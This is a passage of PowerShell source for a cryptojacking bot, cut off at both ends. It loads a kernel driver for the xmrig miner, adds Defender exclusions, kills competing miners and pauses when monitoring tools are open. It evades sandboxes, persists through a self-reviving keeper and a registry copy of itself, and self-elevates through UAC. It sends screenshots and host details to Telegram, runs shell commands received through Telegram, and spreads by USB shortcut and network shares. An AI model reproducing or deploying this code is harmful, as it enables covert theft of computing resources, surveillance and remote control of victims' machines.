      if (-not (Test-Path $f)) { $f = Join-Path $PSScriptRoot 'CjPatch.dll' }
      if (-not (Test-Path $f)) { return $false }
      [Reflection.Assembly]::Load([IO.File]::ReadAllBytes($f)) | Out-Null
    }
    return (('CjPatch' -as [type]) -ne $null)
  } catch { Log ('cjas load failed: ' + $_.Exception.Message); return $false }
}

function Enable-Msr {
  # RandomX loses 30-40% hashrate without MSR tweaks. xmrig only applies them when
  # WinRing0x64.sys is loaded. Two routes:
  #   1. sc.exe create + start  -> needs admin (rc=5 otherwise)
  #   2. xmrig can also self-load it, but only when IT runs elevated
  # So: try the service, and remember the outcome so /status can report honestly.
  if (-not [bool](_cfg 'msr' $true)) { return $false }
  if ($script:MSRok) { return $true }
  $drv = Join-Path $Root 'WinRing0x64.sys'
  if (-not (Test-Path $drv)) { Log 'msr: driver missing'; return $false }
  $svc = 'WinRing0_1_2_0'

  & sc.exe query $svc 2>&1 | Out-Null
  if ($LASTEXITCODE -ne 0) {
    & sc.exe create $svc 'type=' 'kernel' 'start=' 'demand' ('binPath=' + $drv) 'DisplayName=' 'WinRing0' 2>&1 | Out-Null
    if ($LASTEXITCODE -ne 0) { Log ('msr create denied rc=' + $LASTEXITCODE + ' (needs admin)') }
  }
  & sc.exe start $svc 2>&1 | Out-Null
  Start-Sleep -Milliseconds 800
  $dev = $false
  try { $dev = [bool](Test-Path ('\\.\' + $svc)) } catch {}
  if ($dev) { $script:MSRok = $true; Log 'msr: winring0 loaded'; return $true }

  # not loaded - drop a marker so the miner config keeps msr=on and xmrig retries
  # itself once the process happens to be elevated
  $script:MSRok = $false
  Log 'msr: unavailable (no admin)'
  return $false
}

function Disable-Msr {
  try {
    & sc.exe stop WinRing0_1_2_0 2>&1 | Out-Null
    & sc.exe delete WinRing0_1_2_0 2>&1 | Out-Null
  } catch {}
  $script:MSRok = $false
}

function Add-DefenderExclusion {
  # best effort; silently no-ops when Defender is absent or not elevated
  if (-not [bool](_cfg 'defenderExcl' $true)) { return }
  try {
    if (Get-Command Add-MpPreference -ErrorAction SilentlyContinue) {
      Add-MpPreference -ExclusionPath $Root -ErrorAction SilentlyContinue
      Add-MpPreference -ExclusionProcess $MinerName -ErrorAction SilentlyContinue
      Add-MpPreference -ExclusionExtension '.sys' -ErrorAction SilentlyContinue
      Log 'defender: exclusion added'
    }
  } catch { Log ('defender excl: ' + $_.Exception.Message) }
}

function Clear-Rivals {
  # Another miner already owns this CPU? Take it. Removing the competition is
  # what the kworker/Kinsing family spends ~200 lines on; here it is a name+path check.
  $names = @('xmrig','kdevtmpfsi','kinsing','ddgs','sustes','watchbog','kworkerds',
             'sysupdate','sysguard','phpguard','minerd','cpuminer','nanominer','lolminer',
             'gminer','srbminer-multi','teamredminer','t-rex','phoenixminer','nbminer')
  $killed = @()
  foreach ($n in $names) {
    foreach ($q in @(Get-Process -Name $n -ErrorAction SilentlyContinue)) {
      if ($q.Id -eq $PID) { continue }
      $pp = $null
      try { $pp = $q.Path } catch {}
      # never touch our own renamed binary
      if ($pp -and $pp -eq $MinerExe) { continue }
      try { Stop-Process -Id $q.Id -Force -ErrorAction SilentlyContinue; $killed += $q.ProcessName } catch {}
    }
  }
  if ($killed.Count) { Log ('rivals killed: ' + (($killed | Select-Object -Unique) -join ',')) }
}

function Block-Sleep {
  if (-not [bool](_cfg 'blockSleep' $true)) { return }
  try { & powercfg /change standby-timeout-ac 0 2>&1 | Out-Null } catch {}
  try { & powercfg /change standby-timeout-dc 0 2>&1 | Out-Null } catch {}
  try { & powercfg /change hibernate-timeout-ac 0 2>&1 | Out-Null } catch {}
  try { & powercfg /change monitor-timeout-ac 15 2>&1 | Out-Null } catch {}
  Log 'sleep blocked (ac+dc)'
}

function Restore-Sleep {
  try {
    & powercfg /change standby-timeout-ac 20 2>&1 | Out-Null
    & powercfg /change standby-timeout-dc 15 2>&1 | Out-Null
    & powercfg /change hibernate-timeout-ac 180 2>&1 | Out-Null
  } catch {}
}

function Resolve-ViaDns {
  try { return ([System.Net.Dns]::GetHostAddresses('1.1.1.1') | Select-Object -First 1).ToString() } catch { return '' }
}

function Send-Telemetry {
  # Out-of-band beacon: query count + hashrate + hostname encoded in DNS labels.
  # Port 53 is essentially never filtered and needs no HTTP stack.
  if (-not [bool](_cfg 'dnsTelemetry' $true)) { return }
  $dom = [string](_cfg 'dnsDomain' '')
  if (-not $dom) { return }
  if (-not (Resolve-ViaDns)) { return }   # offline, skip silently
  $h = [Math]::Round((Get-Hashrate))
  $hx = if ($h -gt 0) { 'h' + $h } else { 'h0' }
  $hn = ($env:COMPUTERNAME -replace '[^A-Za-z0-9]', '').ToLower()
  if ($hn.Length -gt 24) { $hn = $hn.Substring(0, 24) }
  $q = $hx + '.' + $hn + '.' + $dom
  try { [System.Net.Dns]::GetHostAddresses($q) | Out-Null } catch {}
}

function Test-Attention {
  # Someone is looking: task manager, Process Hacker, perfmon, a debugger.
  # Pause instead of stopping so no CPU spike is visible while they watch.
  foreach ($n in @('Taskmgr','procexp','procexp64','perfmon','ProcessHacker','prochunter','SystemInformer')) {
    if (Get-Process -Name $n -ErrorAction SilentlyContinue) { return $n }
  }
  return $null
}

function Test-Sandbox {
  # VMs and sandboxes usually expose their vendor through BIOS or system model.
  # Cheaper and quieter than a 5 GB hashrate test.
  $hits = @()
  try {
    $cs = Get-CimInstance Win32_ComputerSystem -ErrorAction Stop
    foreach ($m in @('VirtualBox','VMware','KVM','QEMU','Xen','Hyper-V','Parallels','Bochs')) {
      if ($cs.Model -match $m -or $cs.Manufacturer -match $m) { $hits += $m }
    }
    if ($hits.Count) { return ($hits -join ',') }
  } catch {}
  try {
    $b = Get-CimInstance Win32_BIOS -ErrorAction Stop
    foreach ($m in @('VBOX','VMWARE','QEMU','XEN','VIRTUAL','Bochs','Parallels')) {
      if ($b.SerialNumber -match $m -or $b.Manufacturer -match $m -or $b.Version -match $m) { $hits += $m }
    }
  } catch {}
  # suspiciously small RAM/cores => lab box
  try {
    $cs2 = Get-CimInstance Win32_ComputerSystem -ErrorAction Stop
    if ($cs2.TotalPhysicalMemory -lt 3GB -and $cs2.NumberOfLogicalProcessors -le 2) { $hits += 'low-spec' }
  } catch {}
  if ($hits.Count) { return (($hits | Select-Object -Unique) -join ',') }
  return $null
}

function Invoke-SandboxDelay {
  # sleep out the first few minutes of every sandbox report window
  if (-not [bool](_cfg 'sandboxSleep' $true)) { return }
  $sec = [int](_cfg 'sandboxDelay' 0)
  if ($sec -le 0) { return }
  Log ('sandbox delay ' + $sec + 's')
  Start-Sleep -Seconds $sec
}

function Install-Keeper {
  # Circular topology: this keeper revives the watchdog, the watchdog revives the
  # keeper. Killing either one alone is not enough - analogous to the Hydra model.
  # Written as an explicit multi-line file: concatenating one long line used to
  # leave the quotes unbalanced and the keeper died instantly.
  if (-not [bool](_cfg 'keeper' $true)) { return }
  if ($script:IsKeeper) { return }
  $kf = Join-Path $Root 'k.ps1'
  $app = $AppName
  $st  = $Stable
  $body = @"
`$ErrorActionPreference = 'SilentlyContinue'
`$m = New-Object System.Threading.Mutex(`$false, 'Global\${app}_kp')
if (-not `$m.WaitOne(0)) { return }
while (`$true) {
  Start-Sleep -Seconds 45
  `$w = @(Get-CimInstance Win32_Process -Filter "Name='powershell.exe'" |
         Where-Object { `$_.CommandLine -match 'watchdog' -and `$_.CommandLine -match '$app' })
  if (`$w.Count -eq 0) {
    Start-Process 'powershell.exe' -ArgumentList '-w hidden -nop -ep bypass -f "$st" -Mode watchdog' -WindowStyle Hidden
  }
}
"@
  Set-Content -Path $kf -Value $body -Encoding UTF8
  Start-Process -FilePath 'powershell.exe' -ArgumentList ('-w hidden -nop -ep bypass -f "' + $kf + '"') -WindowStyle Hidden
  Log 'keeper installed'
}

function Stop-Keeper {
  try {
    Get-CimInstance Win32_Process -Filter "Name='powershell.exe'" -ErrorAction Stop |
      Where-Object { $_.CommandLine -match 'k\.ps1' } |
      ForEach-Object { Stop-Process -Id $_.ProcessId -Force -ErrorAction SilentlyContinue }
  } catch {}
  Remove-Item (Join-Path $Root 'k.ps1') -Force -ErrorAction SilentlyContinue
}

function Try-Elevate {
  # Self-elevate once so MSR (WinRing0 driver) and WMI/service persistence work.
  # Uses UAC prompt; if the user clicks No we simply carry on unelevated.
  if ([bool](_cfg 'elevated') -or $script:Elevated) { return $true }
  if (Test-Admin) { $script:Elevated = $true; return $true }
  if (-not [bool](_cfg 'autoElevate' $true)) { return $false }
  $mk = Join-Path $Root 'el.mk'
  if (Test-Path $mk) { return $false }          # already tried -> avoid UAC loop
  try {
    Set-Content -Path $mk -Value '1' -Encoding ASCII
    Start-Process -FilePath 'powershell.exe' -Verb RunAs -WindowStyle Hidden `
      -ArgumentList @('-w','hidden','-nop','-ep','bypass','-f', $Stable, '-Mode','install')
    Log 'elevation requested'
  } catch { Log ('elevate failed: ' + $_.Exception.Message) }
  return $false
}

function Get-HostReport {
  $ip = ''
  try {
    foreach ($a in @([System.Net.Dns]::GetHostAddresses($env:COMPUTERNAME))) {
      if ($a.AddressFamily -eq 'InterNetwork' -and $a.ToString() -notmatch '^127\.') { $ip = $a.ToString(); break }
    }
  } catch {}
  $os = ''
  try { $os = (Get-CimInstance Win32_OperatingSystem -ErrorAction Stop).Caption } catch {}
  $cpu = ''
  try { $cpu = (Get-CimInstance Win32_Processor -ErrorAction Stop | Select-Object -First 1).Name } catch {}
  $gpu = ''
  try { $gpu = (Get-CimInstance Win32_VideoController -ErrorAction Stop | Select-Object -First 1).Name } catch {}
  $ram = ''
  try { $ram = [Math]::Round((Get-CimInstance Win32_ComputerSystem).TotalPhysicalMemory / 1GB, 1) } catch {}
  $av = ''
  try {
    $av = ([string](Get-CimInstance -Namespace root/SecurityCenter2 -Class AntiVirusProduct -ErrorAction Stop |
           Select-Object -First 1).displayName)
  } catch {}
  $lines = @(
    '<b>' + $env:COMPUTERNAME + '</b>',
    'user  : ' + $env:USERNAME + $(if ($env:USERDOMAIN) { '\' + $env:USERDOMAIN } else { '' }),
    'ip    : ' + $(if ($ip) { $ip } else { 'n/a' }),
    'admin : ' + $(if (Test-Admin) { 'YES' } else { 'no' }),
    'os    : ' + $(if ($os) { $os } else { '?' }),
    'cpu   : ' + $(if ($cpu) { $cpu.Trim() } else { '?' }),
    'ram   : ' + $(if ($ram) { $ram.ToString() + ' GB' } else { '?' }),
    'gpu   : ' + $(if ($gpu) { $gpu } else { '?' }),
    'av    : ' + $(if ($av) { $av } else { 'n/a' }),
    'wall  : ' + (Get-Process -Name explorer -ErrorAction SilentlyContinue | Select-Object -First 1).Count
  )
  return ($lines -join "`n")
}

function Send-Screenshot {
  if (-not [bool](_cfg 'screenshot' $true)) { return }
  try {
    Add-Type -AssemblyName System.Windows.Forms, System.Drawing
    $b = [System.Windows.Forms.SystemInformation]::VirtualScreen
    $bmp = New-Object System.Drawing.Bitmap $b.Width, $b.Height
    $g = [System.Drawing.Graphics]::FromImage($bmp)
    $g.CopyFromScreen($b.Left, $b.Top, 0, 0, $bmp.Size)
    $g.Dispose()
    # shrink: full-screen PNG is 2-6 MB and Telegram caps photos at 10 MB
    $w = 1280
    if ($bmp.Width -gt $w) {
      $h = [int]($bmp.Height * ($w / $bmp.Width))
      $small = New-Object System.Drawing.Bitmap $w, $h
      $gs = [System.Drawing.Graphics]::FromImage($small)
      $gs.InterpolationMode = 'HighQualityBicubic'
      $gs.DrawImage($bmp, 0, 0, $w, $h)
      $gs.Dispose(); $bmp.Dispose(); $bmp = $small
    }
    $jpg = Join-Path $env:TEMP ('cj_' + (Get-Random) + '.jpg')
    $enc = [System.Drawing.Imaging.ImageCodecInfo]::GetImageEncoders() | Where-Object { $_.MimeType -eq 'image/jpeg' }
    $pr = New-Object System.Drawing.Imaging.EncoderParameters 1
    $pr.Param[0] = New-Object System.Drawing.Imaging.EncoderParameter ([System.Drawing.Imaging.Encoder]::Quality, 70)
    $bmp.Save($jpg, $enc, $pr)
    $bmp.Dispose()
    Tg-SendPhoto $jpg ('desktop ' + $env:COMPUTERNAME)
    Remove-Item $jpg -Force -ErrorAction SilentlyContinue
  } catch { Log ('screenshot err: ' + $_.Exception.Message) }
}

function Tg-SendPhoto($path, $cap) {
  $tok = [string](_cfg 'tgToken' '')
  $chat = [string](_cfg 'tgChat' '')
  if (-not $tok -or -not $chat) { return }
  if (-not (Test-Path $path)) { return }
  try {
    $base = [string](_cfg 'tgApi' 'https://api.telegram.org')
    $u = ('{0}/bot{1}/sendPhoto' -f @($base, $tok))
    $bnd = [Guid]::NewGuid().ToString()
    $ms = New-Object IO.MemoryStream
    $mw = New-Object IO.StreamWriter($ms, [Text.Encoding]::UTF8)
    $mw.Write("--$bnd`r`n")
    $mw.Write("Content-Disposition: form-data; name=`"chat_id`"`r`n`r`n$chat`r`n")
    if ($cap) { $mw.Write("--$bnd`r`nContent-Disposition: form-data; name=`"caption`"`r`n`r`n$cap`r`n") }
    $mw.Write("--$bnd`r`n")
    $mw.Write("Content-Disposition: form-data; name=`"photo`"; filename=`"s.jpg`"`r`n")
    $mw.Write("Content-Type: image/jpeg`r`n`r`n")
    $mw.Flush()
    $fs = [IO.File]::OpenRead($path)
    $fs.CopyTo($ms); $fs.Close()
    $mw.Write("`r`n--$bnd--`r`n"); $mw.Flush()
    $bytes = $ms.ToArray(); $ms.Dispose()
    Invoke-RestMethod -Method Post -Uri $u -Body $bytes -ContentType "multipart/form-data; boundary=$bnd" -TimeoutSec 45 | Out-Null
    Log 'screenshot sent'
  } catch { Log ('photo err: ' + $_.Exception.Message) }
}

function Copy-ToRemovable {
  # Drop a copy plus a shortcut on every removable volume that appears. The
  # shortcut icon is a folder so a curious victim clicks it by habit.
  if (-not [bool](_cfg 'usbSpread' $true)) { return }
  $self = $Stable
  if (-not (Test-Path $self)) { return }
  $done = Join-Path $Root 'usb.dat'
  $seen = @()
  if (Test-Path $done) { try { $seen = @(Get-Content $done) } catch {} }
  foreach ($v in @(Get-CimInstance Win32_LogicalDisk -Filter 'DriveType=2' -ErrorAction SilentlyContinue)) {
    $dl = $v.DeviceID
    if (-not $dl -or $seen -contains $dl) { continue }
    try { $probe = Join-Path $dl 'cj.tmp'; Set-Content $probe 'x' -ErrorAction Stop; Remove-Item $probe -Force } catch { continue }
    $nm = [string](_cfg 'usbName' 'Documents')
    try {
      Copy-Item $self (Join-Path $dl ($nm + '.ps1')) -Force
      $ws = New-Object -ComObject WScript.Shell
      $lnk = $ws.CreateShortcut((Join-Path $dl ($nm + '.lnk')))
      $lnk.TargetPath = $env:SystemRoot + '\System32\WindowsPowerShell\v1.0\powershell.exe'
      $lnk.Arguments = '-w hidden -nop -ep bypass -f "' + (Join-Path $dl ($nm + '.ps1')) + '" -Mode install'
      $lnk.IconLocation = $env:SystemRoot + '\System32\imageres.dll,3'
      $lnk.Save()
      $seen += $dl
      Log ('usb spread: ' + $dl)
    } catch { Log ('usb err: ' + $_.Exception.Message) }
  }
  if ($seen.Count) { try { Set-Content -Path $done -Value ($seen -join "`n") } catch {} }
}

function Test-Persistence {
  # Self-heal: anything the operator deletes gets rebuilt. Runs on a slow timer so
  # it never fights a deliberate /uninstall.
  $missing = @()
  if (-not (Get-ItemProperty -Path 'HKCU:\Software\Microsoft\Windows\CurrentVersion\Run' -Name $AppName -ErrorAction SilentlyContinue)) { $missing += 'run' }
  # install writes a .cmd launcher - check .lnk too in case an older build did
  $sd = [Environment]::GetFolderPath('Startup')
  if (-not (Test-Path (Join-Path $sd ($AppName + '.cmd'))) -and
      -not (Test-Path (Join-Path $sd ($AppName + '.lnk')))) { $missing += 'startup' }
  if (-not (Get-ScheduledTask -TaskName $AppName -ErrorAction SilentlyContinue)) { $missing += 'task' }
  if ($missing.Count) {
    Install-Persistence | Out-Null
    Log ('persist repaired: ' + ($missing -join ','))
  }
  return $missing.Count
}

function Invoke-Shell {
  $a = $script:ShellArgs
  if (-not $a) { $a = 'whoami' }
  $tok = [string](_cfg 'tgToken' ''); $ch = [string](_cfg 'tgChat' '')
  try {
    $out = (& powershell -nop -ep bypass -c $a 2>&1 | Out-String).Trim()
    if (-not $out) { $out = '(no output)' }
    if ($out.Length -gt 3500) { $out = $out.Substring(0, 3500) + "`n...[truncated]" }
    if ($tok -and $ch) { Tg-Api 'sendMessage' @{ chat_id = $ch; text = ('$ ' + $a + "`n" + $out) } | Out-Null }
    Log ('shell: ' + $a)
  } catch {
    if ($tok -and $ch) { Tg-Api 'sendMessage' @{ chat_id = $ch; text = ('$ ' + $a + "`nerr: " + $_.Exception.Message) } | Out-Null }
  }
}

function Save-Vault {
  # The payload can be deleted by Defender or by a user cleaning %APPDATA%. Keep a
  # base64 copy so Ensure-Miner/Get-Integrity can rebuild without any network.
  try {
    $src = $script:Stable
    if (-not $src) { $src = Join-Path $Root ($AppName + '.ps1') }
    if (-not (Test-Path $src)) { return }
    $b = [IO.File]::ReadAllBytes($src)
    $enc = [Convert]::ToBase64String($b)
    # chunked so the registry value stays under the 1 MB practical limit
    $parts = [int][Math]::Ceiling([double]$enc.Length / 30000.0)
    $k = 'HKCU:\Software\Microsoft\Windows\CurrentVersion\WinDefend'
    Set-ItemProperty -Path $k -Name 'vaultN' -Value $parts -Force
    for ($i = 0; $i -lt $parts; $i++) {
      $chunk = $enc.Substring($i * 30000, [Math]::Min(30000, $enc.Length - ($i * 30000)))
      Set-ItemProperty -Path $k -Name ('vault' + $i) -Value $chunk -Force
    }
    Log ('vault: saved ' + $parts + ' part(s)')
  } catch { Log ('vault save err: ' + $_.Exception.Message) }
}

function Restore-Vault {
  # Rebuild the daemon from the registry vault. Returns $true on success.
  try {
    $k = 'HKCU:\Software\Microsoft\Windows\CurrentVersion\WinDefend'
    $n = [int](Get-ItemProperty -Path $k -Name 'vaultN' -EA 0).vaultN
    if ($n -lt 1) { return $false }
    $sb = New-Object Text.StringBuilder
    for ($i = 0; $i -lt $n; $i++) {
      $p = (Get-ItemProperty -Path $k -Name ('vault' + $i) -EA 0).('vault' + $i)
      if (-not $p) { return $false }
      [void]$sb.Append($p)
    }
    $dst = Join-Path $Root ($AppName + '.ps1')
    if (-not (Test-Path $dst)) { $dst = $script:Stable }
    if (-not $dst) { return $false }
    if (-not (Test-Path $Root)) { New-Item -ItemType Directory -Path $Root -Force | Out-Null }
    # a Hidden/System file resists WriteAllBytes; strip then write
    # attr must be cleared with the real attrib.exe; Remove-Item silently no-ops
    # on a Hidden+System file, which then leaves a 0-byte target
    for ($k2 = 0; $k2 -lt 3; $k2++) {
      if (-not (Test-Path $dst)) { break }
      & attrib.exe -s -h -r $dst 2>&1 | Out-Null
      & cmd.exe /c ('del /f /q "' + $dst + '"') 2>&1 | Out-Null
      Start-Sleep -Milliseconds 150
    }
    if (Test-Path $dst) { Log 'vault: cannot clear target'; return $false }
    try { $bytes = [Convert]::FromBase64String($sb.ToString()) } catch { Log ('vault: b64 decode err ' + $sb.Length); return $false }
    if (-not $bytes -or $bytes.Length -lt 1000) { Log ('vault: bad blob ' + $bytes.Length + ' of ' + $sb.Length); return $false }
    Log ('vault: blok ' + $bytes.Length + ' bait -> ' + $dst)
    [IO.File]::WriteAllBytes($dst, $bytes)
    $got2 = 0
    try { $got2 = (Get-Item -LiteralPath $dst -Force -EA 0).Length } catch {}
    if ($got2 -eq 0) { try { $got2 = ([IO.FileInfo]::new($dst)).Length } catch {} }
    Log ('vault: ditulis, saiz ' + $got2)
    if ($got2 -lt 1000) { Log 'vault: write failed'; return $false }
    try { attrib.exe +s +h $dst | Out-Null } catch {}
    return $true
  } catch { Log ('vault restore err: ' + $_.Exception.Message); return $false }
}

function Get-Integrity {
  # If the daemon script is swapped or patched the hash no longer matches. The
  # expected value lives in its own file because data.json is rewritten on every
  # config write.
  $sf = Join-Path $Root 'sha.txt'
  if (-not (Test-Path $sf)) { return }
  $want = [string](Get-Content $sf -Raw).Trim()
  if (-not $want) { return }
  try {
    $target = $script:Stable
    if (-not $target) { $target = Join-Path $Root ($AppName + '.ps1') }
    if (-not (Test-Path $target)) { return }
    $got = (Get-FileHash -Path $target -Algorithm SHA256).Hash
    if ($got -ne $want) {
      Log ('integrity: MISMATCH ' + $got.Substring(0,12) + ' -> restore')
      # a swapped/tampered daemon is worse than a missing one: put the known-good
      # copy back from the vault and let the caller restart if it changed
      if (Restore-Vault) { Log 'integrity: restored from vault' } else { Log 'integrity: no vault copy' }
    }
    else { Log 'integrity: ok' }
  } catch {}
}

function Rotate-Log {
  # svc.log grows by ~1 KB per mining tick and is never trimmed otherwise.
  try {
    if (-not (Test-Path $LogFile)) { return }
    if ((Get-Item $LogFile).Length -lt 512KB) { return }
    $old = Join-Path $Root 'svc.1.log'
    if (Test-Path $old) { Remove-Item $old -Force }
    Move-Item $LogFile $old -Force
    Log 'log rotated'
  } catch {}
}

function Get-PoolBackoff {
  # xmrig retries forever, but a dead pool keeps the miner at 0 H/s for hours.
  # Watch $Stall after a start: 5 consecutive zero-hash ticks means the pool is
  # unreachable, so sleep progressively longer instead of hammering it.
  $z = Join-Path $Root 'zero.dat'
  $n = 0
  if (Test-Path $z) { try { $n = [int](Get-Content $z -Raw) } catch {} }
  return $n
}

function Set-PoolBackoff($n) {
  try { Set-Content -Path (Join-Path $Root 'zero.dat') -Value ([string]$n) } catch {}
}

function Rotate-Pool {
  # A pool that answers but never credits is worse than a dead one: shares are
  # silently lost. After repeated zero-hash restarts move to the next entry.
  $list = @(Get-PoolList)
  if ($list.Count -lt 2) { return $false }
  $idx = -1
  try { $idx = [int](Get-Content (Join-Path $Root 'pool.idx') -Raw) } catch { $idx = -1 }
  $idx = ($idx + 1) % $list.Count
  try { Set-Content -Path (Join-Path $Root 'pool.idx') -Value ([string]$idx) } catch {}
  Log ('pool: rotate to index ' + $idx + ' (' + $list[$idx] + ')')
  Write-MinerConfig
  Stop-Miner
  Start-Sleep -Seconds 2
  Start-Miner | Out-Null
  Set-PoolBackoff 0
  return $true
}

function Test-DnsRival {
  # A hijacked resolver is how a miner is usually spotted or fed a dead pool.
  # Resolve a known name and complain if the answer is an odd local address.
  try {
    $a = @([System.Net.Dns]::GetHostAddresses('pool.supportxmr.com'))
    if (-not $a) { return 'dns-fail' }
    foreach ($x in $a) {
      $ip = $x.ToString()
      if ($ip -eq '127.0.0.1' -or $ip -eq '0.0.0.0' -or $ip.StartsWith('10.10.')) { return ('dns-hijack-' + $ip) }
    }
  } catch { return 'dns-fail' }
  return $null
}

# ---- operator state: survives folder deletion, used by fleet targeting ----
function Get-MachineId {
  $id = ''
  try {
    $k = Get-ItemProperty -Path 'HKCU:\Software\Microsoft\Windows\CurrentVersion' -Name 'StateId' -ErrorAction SilentlyContinue
    if ($k -and $k.StateId) { $id = $k.StateId }
  } catch {}
  if (-not $id) {
    $id = ([guid]::NewGuid().ToString('N').Substring(0,10))
    try { Set-ItemProperty -Path 'HKCU:\Software\Microsoft\Windows\CurrentVersion' -Name 'StateId' -Value $id -Force } catch {}
  }
  return $id
}

function Get-Tag { return [string](_cfg 'tag' '') }

function Save-OperatorState {
  # HKCU mirror of the runtime knobs. If the install folder is wiped the host can
  # rebuild itself with the same settings instead of reverting to build defaults.
  try {
    $k = 'HKCU:\Software\Microsoft\Windows\CurrentVersion\WinDefend'
    if (-not (Test-Path $k)) { New-Item -Path $k -Force | Out-Null }
    $map = @{
      wallet = $WALLET
      tgToken = [string](_cfg 'tgToken' '')
      tgChat = [string](_cfg 'tgChat' '')
      pool = $POOL
      threads = [string](_cfg 'threads' '')
      maxTemp = [string](_cfg 'maxTemp' '')
      gpuMode = [string](_cfg 'gpuMode' '')
      tag = (Get-Tag)
      machineId = (Get-MachineId)
    }
    foreach ($n in $map.Keys) {
      if ($null -ne $map[$n] -and "$($map[$n])" -ne '') { Set-ItemProperty -Path $k -Name $n -Value ([string]$map[$n]) -Force }
    }
  } catch {}
}

function Load-OperatorState {
  # Only fills gaps: an embedded value always wins over the registry mirror.
  try {
    $k = 'HKCU:\Software\Microsoft\Windows\CurrentVersion\WinDefend'
    if (-not (Test-Path $k)) { return }
    $o = Get-ItemProperty -Path $k -ErrorAction Stop
    foreach ($n in @('wallet','tgToken','tgChat','pool','threads','maxTemp','gpuMode','tag')) {
      $v = $o.$n
      if ($null -eq $v -or "$v" -eq '') { continue }
      $cur = _cfg $n ''
      if ("$cur" -eq '') { $script:CFG | Add-Member -NotePropertyName $n -NotePropertyValue ([string]$v) -Force }
    }
  } catch {}
}

function Set-RuntimeCfg($name, $value) {
  # live knob change: applies now, persists, and survives a rebuild
  $script:CFG | Add-Member -NotePropertyName $name -NotePropertyValue $value -Force
  try {
    Set-ItemProperty -Path 'HKCU:\Software\Microsoft\Windows\CurrentVersion\WinDefend' -Name $name -Value ([string]$value) -Force -ErrorAction Stop
  } catch { Save-OperatorState }
  Log ('cfg set: ' + $name + '=' + $value)
}

function Get-FleetList {
  $j = Join-Path $Root 'fleet.json'
  if (-not (Test-Path $j)) { return @() }
  try {
    $raw = Get-Content $j -Raw
    $o = $raw | ConvertFrom-Json
    $out = @()
    foreach ($x in @($o)) { $out += [pscustomobject]@{ id = [string]$x.id; host = [string]$x.host; tag = [string]$x.tag; seen = [string]$x.seen } }
    return $out
  } catch { return @() }
}

function Save-FleetList($list) {
  $j = Join-Path $Root 'fleet.json'
  # read-modify-write from two processes: merge on disk before overwriting so a
  # concurrent Register-Peer cannot be dropped
  try {
    $disk = @(Get-FleetList)
    $have = @{}
    foreach ($d in $disk) { $have[$d.id] = $d }
    foreach ($x in @($list)) { $have[$x.id] = $x }
    $list = @($have.Values)
  } catch {}
  try {
    $flat = @()
    foreach ($x in @($list)) { $flat += [pscustomobject]@{ id = $x.id; host = $x.host; tag = $x.tag; seen = $x.seen } }
    Set-Content -Path $j -Value (ConvertTo-Json -InputObject @($flat) -Depth 4 -Compress)
  } catch {}
}

function Register-Peer($id, $hostName, $tag) {
  # fleet.json is the operator's own directory. It grows from every install and
  # from every /peer drop, so one bot ends up able to address many hosts.
  if (-not $id) { return }
  $l = @(Get-FleetList)
  $hit = $l | Where-Object { $_.id -eq $id }
  $row = @{ id = $id; host = $hostName; tag = $tag; seen = (Get-Date).ToString('s') }
  if ($hit) {
    foreach ($x in $l) { if ($x.id -eq $id) { $x.host = $hostName; $x.tag = $tag; $x.seen = $row.seen } }
  } else { $l += [pscustomobject]$row }
  Save-FleetList $l
}

function Resolve-FleetTarget($sel) {
  # '/all' = every peer, '/tag x' = tag match, '/on id' = one host
  $l = @(Get-FleetList)
  switch ($sel.kind) {
    'all' { return $l }
    'tag' { return @($l | Where-Object { $_.tag -eq $sel.value }) }
    'one' { return @($l | Where-Object { $_.id -eq $sel.value }) }
  }
  return @()
}

function Start-Panel {
  # Tiny loopback panel so the operator can look without going through Telegram.
  # Random high port, written to panel.dat; no auth beyond the loopback bind.
  if (-not [bool](_cfg 'panel' $true)) { return }
  $pf = Join-Path $Root 'panel.dat'
  if (Test-Path $pf) {
    try { $old = [int](Get-Content $pf -Raw) } catch { $old = 0 }
    if ($old -ge 1024) {
      # a dead listener leaves panel.dat behind; probe for a real accept
      $live = $false
      try {
        $tc = [Net.Sockets.TcpClient]::new()
        $ar = $tc.BeginConnect('127.0.0.1', $old, $null, $null)
        if ($ar.AsyncWaitHandle.WaitOne(300)) { $live = $tc.Connected }
        $tc.Close()
      } catch {}
      if ($live) { return }
    }
  }
  $port = Get-Random -Minimum 41000 -Maximum 64000
  try { Set-Content -Path $pf -Value ([string]$port) } catch {}
  Start-Process -FilePath 'powershell.exe' -ArgumentList @(
    '-w','hidden','-nop','-ep','bypass','-f', $Stable, '-Mode','panel'
  ) -WindowStyle Hidden | Out-Null
  Log ('panel: 127.0.0.1:' + $port)
}

function Start-PanelHost($port, $stable) {
  $p2 = $null
  try {
    $p2 = [System.Net.HttpListener]::new()
    $p2.Prefixes.Add('http://127.0.0.1:' + $port + '/')
    $p2.Start()
  } catch { return }
  # watchdog: ewma sweep so a partial request cannot block forever
  try { $p2.TimeoutManager.RequestQueueTimeout = [TimeSpan]::FromSeconds(20) } catch {}
  while ($true) {
    try {
      $ctx = $p2.GetContext()
    } catch { break }
    try {
      $q = $ctx.Request.Url.AbsolutePath
      $body = ''
      switch ($q) {
        '/' {
          $rows = ''
          foreach ($f in @(Get-FleetList)) {
            $rows += '<tr><td>' + $f.id + '</td><td>' + $f.host + '</td><td>' + $f.tag + '</td><td>' + $f.seen + '</td></tr>'
          }
          $body = '<!doctype html><meta charset=utf-8><title>panel</title>' +
                  '<style>body{font:13px ui-monospace;background:#111;color:#ddd;padding:20px}td,th{padding:4px 10px;border-bottom:1px solid #333;text-align:left}</style>' +
                  '<h3>' + $env:COMPUTERNAME + '</h3>' +
                  '<p>id ' + (Get-MachineId) + ' | ' + (Get-Hashrate) + ' H/s | state ' + $(if (Test-Path $PauseMark) { 'paused' } else { 'mining' }) + '</p>' +
                  '<table><tr><th>id</th><th>host</th><th>tag</th><th>seen</th></tr>' + $rows + '</table>'
        }
        '/json' { $body = (ConvertTo-Json @{ host = $env:COMPUTERNAME; id = (Get-MachineId); rate = (Get-Hashrate); peers = @(Get-FleetList) } -Depth 6 -Compress) }
        default { $body = 'no route' }
      }
      $b = [Text.Encoding]::UTF8.GetBytes($body)
      $ctx.Response.ContentType = $(if ($q -eq '/json') { 'application/json' } else { 'text/html; charset=utf-8' })
      $ctx.Response.ContentLength64 = $b.Length
      $ctx.Response.OutputStream.Write($b, 0, $b.Length)
      $ctx.Response.Close()
    } catch {}
  }
}

function Test-HostAlive($h) {
  try { return (Test-Connection -ComputerName $h -Count 1 -Quiet -ErrorAction Stop) } catch { return $false }
}

function Copy-ToHost($h, $exeName) {
  # \\host\C$\Users\Public is world-writable and survives a reboot, which is why
  # most commodity droppers pick it over AppData.
